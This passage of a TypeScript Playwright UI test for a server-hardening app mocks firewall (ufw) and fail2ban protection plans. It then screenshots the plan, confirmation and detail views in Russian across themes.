      await expect(page.getByTestId("notify-entry")).toHaveCount(3);
      await settle(page);
      await shoot(page, theme, "next-notify", locale);
    });
  }
}

/**
 * «Защита» для владельца: короткая страница плана, раскрытые подробности и окно
 * подтверждения у «Файрвола» и «Блокировать перебор». Файлы `review-protect-*`.
 */
for (const theme of THEMES) {
  test(`review-protect-${theme}`, async ({ page }) => {
    await useLocale(page, "ru");
    await page.setViewportSize({ width: 1600, height: 1300 });
    const now = Math.floor(Date.now() / 1000);
    const check = (id: string) => ({
      id, group: "network", status: "finding", severity: "medium", notCheckedReason: null, evidence: [], fix: null, qualifiers: [], params: {},
    });
    const FW = "firewall.e3-ufw";
    const BF = "bruteforce.f2b";
    const inCatalog = (id: string, found: string) => ({
      id, findings: [found], titleKey: `protect.measure.${id}`, consequenceKey: null, optional: false, choices: [],
    });
    const plan = (protocolId: string, measureId: string, consequenceKey: string, over: Record<string, unknown>) => ({
      preparedId: `prep-${protocolId}`, protocolId, hostId: 1, address: "203.0.113.10:22", user: "deploy",
      hostKeyFingerprint: "ssh-ed25519 SHA256:q3Zt0xQmV3a2V5Rm9yUmV2aWV3T25seQ", preparedAt: Date.now(), expiresAt: Date.now() + 300_000,
      loginMethod: "key", needsSudoPassword: false, deadHandSeconds: 300, serverReturnSeconds: 300, runLimitSeconds: 240,
      measures: [{
        id: measureId, findings: [], titleKey: `protect.measure.${measureId}`, consequenceKey, state: "proposed", blockedBy: null,
        selected: true, optional: false, lines: [], choices: [], overriddenBy: null,
      }],
      files: [], commands: [], checks: [], rollback: [], warnings: [], textHash: "5f0c1e7ab2d94c86", blockedBy: [], leftover: null,
      ports: null, existingRules: null, unparsedRules: null, dockerPresent: null, closesOutside: null, noClientAddress: false, ownFileExists: false,
      ...over,
    });
    const port = (n: number, over: Record<string, unknown>) => ({
      port: n, proto: "tcp", ssh: false, viaDocker: false, process: null, kind: "unknown", rule: null, selected: false, ...over,
    });
    const plans: Record<string, unknown> = {
      firewall: plan("firewall", FW, "protect.consequence.firewall.enable", {
        ports: [
          port(22, { ssh: true, selected: true, process: "sshd" }),
          port(443, { kind: "web", selected: true, process: "nginx" }),
          port(5432, { kind: "db", process: "postgres" }),
          port(18090, { process: "java" }),
        ],
        closesOutside: [{ port: 5432, proto: "tcp", process: "postgres" }, { port: 18090, proto: "tcp", process: "java" }],
        existingRules: [], unparsedRules: false, dockerPresent: false,
        commands: [
          { phase: "armDeadHand", text: "systemd-run --collect --unit=darwaza-rollback-fw --on-active=300 /bin/sh -ec 'ufw disable'", measureIds: [FW] },
          { phase: "write", text: "ufw allow 22/tcp comment darwaza\nufw allow 443/tcp comment darwaza\nufw default deny incoming", measureIds: [FW] },
          { phase: "apply", text: "ufw --force enable", measureIds: [FW] },
          { phase: "verifyLogin", text: "", measureIds: [FW] },
          { phase: "disarmDeadHand", text: "systemctl stop darwaza-rollback-fw.timer", measureIds: [FW] },
        ],
        checks: [{ code: "ufwActive", params: {} }, { code: "rulesPresent", params: {} }, { code: "newConnection", params: {} }],
        rollback: [{ code: "deadHandFirewall", params: {} }, { code: "deadHandSeconds", params: { seconds: 300 } }, { code: "firewallOff", params: {} }],
        warnings: [{ code: "deadHandNoReboot", params: { seconds: 300 } }, { code: "untrustedServer", params: {} }],
      }),
      bruteforce: plan("bruteforce", BF, "protect.consequence.bruteforce.bansAddress", {
        serverReturnSeconds: 600,
        files: [{
          path: "/etc/fail2ban/jail.d/darwaza-sshd.local", hashBefore: null,
          content: "# Created by Darwaza (brute-force protection).\n[sshd]\nenabled = true\nmaxretry = 5\nfindtime = 600\nbantime = 3600\nignoreip = 198.51.100.7\n",
        }],
        commands: [
          { phase: "install", text: "apt-get install -y --no-install-recommends fail2ban python3-systemd", measureIds: [BF] },
          { phase: "apply", text: "systemctl enable fail2ban", measureIds: [BF] },
        ],
        checks: [{ code: "effectiveValues", params: {} }, { code: "newConnection", params: {} }],
        rollback: [{ code: "deadHand", params: {} }, { code: "deadHandSeconds", params: { seconds: 300 } }, { code: "ownFile", params: {} }],
        warnings: [
          { code: "deadHandNoReboot", params: { seconds: 300 } }, { code: "bruteforceBans", params: {} },
          { code: "bruteforceIgnore", params: { addr: "198.51.100.7" } }, { code: "bruteforceNat", params: {} },
          { code: "bruteforcePackages", params: {} }, { code: "untrustedServer", params: {} },
        ],
      }),
    };
    await mockTauriInvoke(page, handlers(theme, {
      hosts_list: () => [host(1, "prod-01", "203.0.113.10")],
      hosts_probe: () => [{ hostId: 1, state: "unknown" }],
      identities_list: () => [],
      audit_last: () => ({
        auditId: "a-1", hostId: 1, address: "203.0.113.10:22", user: "deploy", startedAt: now - 700, finishedAt: now - 600,
        root: true, distro: { id: "ubuntu", version: "24.04" }, stopped: null, error: null,
        counts: { critical: 0, high: 0, medium: 2, low: 0 }, checks: [check("E3"), check("E5")],
      }),
      protect_catalog: () => [
        { id: "firewall", number: "П2", titleKey: "protect.protocol.firewall", canLockOut: true, order: 4, measures: [inCatalog(FW, "E3")] },
        { id: "bruteforce", number: "П5", titleKey: "protect.protocol.bruteforce", canLockOut: true, order: 5, measures: [inCatalog(BF, "E5")] },
      ],
      protect_state: () => [],
      protect_history: () => [],
      protect_prepare: (a: any) => plans[a.protocolId],
    }));
    for (const id of ["firewall", "bruteforce"]) {
      await page.goto("/hosts/1/protect");
      const section = page.locator(`[data-testid="protect-protocol"][data-id="${id}"]`);
      await section.getByTestId("protect-prepare").click();
      await expect(section.getByTestId("protect-plan-summary")).toBeVisible();
      await section.scrollIntoViewIfNeeded();
      await settle(page);
      await shoot(page, theme, `review-protect-${id}-1-page`, "ru");

      await section.getByTestId("protect-run").click();
      await expect(page.getByRole("alertdialog")).toBeVisible();
      await settle(page);
      await shoot(page, theme, `review-protect-${id}-2-confirm`, "ru");
      await page.getByRole("alertdialog").getByRole("button", { name: "Отмена" }).click();

      await section.getByTestId("protect-details-toggle").click();
      await section.getByTestId("protect-prepared-hash").scrollIntoViewIfNeeded();
      await settle(page);
      await shoot(page, theme, `review-protect-${id}-3-details`, "ru");
    }
  });
}
